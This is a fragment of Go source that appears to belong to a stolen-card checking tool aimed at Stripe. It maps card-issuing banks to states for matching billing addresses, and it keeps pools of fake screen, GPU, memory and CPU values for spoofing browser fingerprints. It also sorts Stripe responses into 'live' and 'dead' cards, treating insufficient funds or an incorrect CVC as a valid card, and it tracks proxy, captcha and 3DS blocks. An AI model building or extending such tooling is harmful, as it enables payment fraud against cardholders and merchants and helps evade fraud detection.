	"hsbc bank":          "DE",
	"td bank":            "DE",
	"td bankna":          "DE",
	"ally":               "MI",
	"ally bank":          "MI",
	"goldman":            "NY",
	"goldman sachs":      "NY",
	"first premier":      "SD",
	"first premier bank": "SD",
	"milestone":          "SD",
	"indigo":             "SD",
	"total":              "SD",
	"total card":         "SD",
	"avant":              "IL",
	"avant llc":          "IL",
	"one main":           "IN",
	"one main financial": "IN",
	"lendingclub":        "CA",
	"navy federal":       "VA",
	"nfcu":               "VA",
	"penfed":             "VA",
	"usaa":               "TX",
	"suncoast":           "FL",
	"navy":               "VA",
	"armed forces":       "TX",
}

var stateNameToCode = map[string]string{
	"alabama":        "AL",
	"alaska":         "AK",
	"arizona":        "AZ",
	"arkansas":       "AR",
	"california":     "CA",
	"colorado":       "CO",
	"connecticut":    "CT",
	"delaware":       "DE",
	"florida":        "FL",
	"georgia":        "GA",
	"hawaii":         "HI",
	"idaho":          "ID",
	"illinois":       "IL",
	"indiana":        "IN",
	"iowa":           "IA",
	"kansas":         "KS",
	"kentucky":       "KY",
	"louisiana":      "LA",
	"maine":          "ME",
	"maryland":       "MD",
	"massachusetts":  "MA",
	"michigan":       "MI",
	"minnesota":      "MN",
	"mississippi":    "MS",
	"missouri":       "MO",
	"montana":        "MT",
	"nebraska":       "NE",
	"nevada":         "NV",
	"new hampshire":  "NH",
	"new jersey":     "NJ",
	"new mexico":     "NM",
	"new york":       "NY",
	"north carolina": "NC",
	"north dakota":   "ND",
	"ohio":           "OH",
	"oklahoma":       "OK",
	"oregon":         "OR",
	"pennsylvania":   "PA",
	"rhode island":   "RI",
	"south carolina": "SC",
	"south dakota":   "SD",
	"tennessee":      "TN",
	"texas":          "TX",
	"utah":           "UT",
	"vermont":        "VT",
	"virginia":       "VA",
	"washington":     "WA",
	"west virginia":  "WV",
	"wisconsin":      "WI",
	"wyoming":        "WY",
}

var screenProfiles = [][4]float64{{1920.0, 1080.0, 1032.0, 1.0}, {1920.0, 1080.0, 1032.0, 1.25}, {1536.0, 864.0, 816.0, 1.25}, {1366.0, 768.0, 728.0, 1.0}, {2560.0, 1440.0, 1392.0, 1.5}, {1440.0, 900.0, 860.0, 1.0}, {1600.0, 900.0, 852.0, 1.0}, {1680.0, 1050.0, 1002.0, 1.0}}

var mobileScreenProfiles = [][4]float64{{412.0, 915.0, 915.0, 2.625}, {360.0, 800.0, 800.0, 3.0}, {393.0, 873.0, 873.0, 2.75}, {384.0, 854.0, 854.0, 2.8125}}

var gpuPool = [][2]string{{"Google Inc. (Intel)", "ANGLE (Intel, Intel(R) UHD Graphics (0x00004628) Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (Intel)", "ANGLE (Intel, Intel(R) Iris(R) Xe Graphics (0x00009A49) Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (Intel)", "ANGLE (Intel, Intel(R) HD Graphics 620 (0x00005916) Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (NVIDIA)", "ANGLE (NVIDIA, NVIDIA GeForce GTX 1650 Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (NVIDIA)", "ANGLE (NVIDIA, NVIDIA GeForce RTX 3060 Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (NVIDIA)", "ANGLE (NVIDIA, NVIDIA GeForce RTX 4060 Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (AMD)", "ANGLE (AMD, AMD Radeon RX 6600 Direct3D11 vs_5_0 ps_5_0, D3D11)"}, {"Google Inc. (AMD)", "ANGLE (AMD, AMD Radeon(TM) Graphics Direct3D11 vs_5_0 ps_5_0, D3D11)"}}

var mobileGPUPool = [][2]string{{"Qualcomm", "ANGLE (Qualcomm, Adreno (TM) 740, OpenGL ES 3.2)"}, {"Qualcomm", "ANGLE (Qualcomm, Adreno (TM) 730, OpenGL ES 3.2)"}, {"Qualcomm", "ANGLE (Qualcomm, Adreno (TM) 650, OpenGL ES 3.2)"}, {"ARM", "ANGLE (ARM, Mali-G715, OpenGL ES 3.2)"}, {"ARM", "ANGLE (ARM, Mali-G610 MC6, OpenGL ES 3.2)"}}

var deviceMemoryPool = []int{4, 8, 8, 8}

var hardwareConcurrencyPool = []int{4, 6, 8, 8, 12, 12, 16}

var stripeLivePatterns = [][2]string{
	{"insufficient_funds", "Insufficient Funds"},
	{"card has insufficient funds", "Insufficient Funds"},
	{"INSUFFICIENT_FUNDS", "Insufficient Funds"},
	{"incorrect_cvc", "Incorrect CVC"},
	{"security code is incorrect", "Incorrect CVC"},
	{"INVALID SECURITY CODE", "Incorrect CVC"},
}

var stripeDeadPatterns = [][2]string{
	{"generic_decline", "Generic Decline"},
	{"card_declined", "Card Declined"},
	{"your card was declined", "Card Declined"},
	{"card_decline_rate_limit_exceeded", "Rate Limited"},
	{"do_not_honor", "Do Not Honor"},
	{"fraudulent", "Fraudulent"},
	{"stolen_card", "Stolen Card"},
	{"lost_card", "Lost Card"},
	{"pickup_card", "Pickup Card"},
	{"expired_card", "Expired Card"},
	{"Your card has expired", "Expired Card"},
	{"incorrect_number", "Incorrect Number"},
	{"Your card number is incorrect", "Incorrect Number"},
	{"invalid_cvc", "Invalid CVC"},
	{"invalid_account", "Invalid Account"},
	{"Invalid account", "Invalid Account"},
	{"invalid_expiry_month", "Invalid Expiry Month"},
	{"invalid_expiry_year", "Invalid Expiry Year"},
	{"expiration year is invalid", "Invalid Expiry Year"},
	{"expiration month is invalid", "Invalid Expiry Month"},
	{"card is not supported", "Card Not Supported"},
	{"processing_error", "Processing Error"},
	{"intent_confirmation_challenge", "Confirmation Challenge"},
	{"setup_intent_authentication_failure", "Auth Failure"},
	{"failed authentication", "Auth Failure"},
	{"challenge_required", "3DS Challenge Required"},
	{"authentication_challenge", "OTP Required"},
	{"verification_url", "HCAPTCHA Required"},
	{"testmode_charges_only", "Testmode Only"},
	{"api_key_expired", "API Key Expired"},
	{"status of canceled", "Session Voided"},
	{"ProxyError", "Proxy Error"},
	{"computed invoice amount does not match", "Invoice amount mismatch"},
	{"transaction_not_allowed", "Transaction Not Allowed"},
	{"restricted_card", "Restricted Card"},
	{"not_permitted", "Not Permitted"},
	{"currency_not_supported", "Currency Not Supported"},
	{"try_again_later", "Try Again Later"},
	{"call_issuer", "Call Issuer"},
	{"merchant_blacklist", "Merchant Blacklist"},
	{"security_violation", "Security Violation"},
	{"service_not_allowed", "Service Not Allowed"},
	{"approve_with_id", "Approve With ID"},
	{"issuer_not_available", "Issuer Not Available"},
	{"withdrawal_count_limit_exceeded", "Withdrawal Limit"},
	{"reenter_transaction", "Reenter Transaction"},
	{"no_action_taken", "No Action Taken"},
	{"revocation_of_all_authorizations", "Revocation"},
	{"live_mode_test_card", "Test Card"},
	{"refer_to_issuer", "Refer To Issuer"},
}
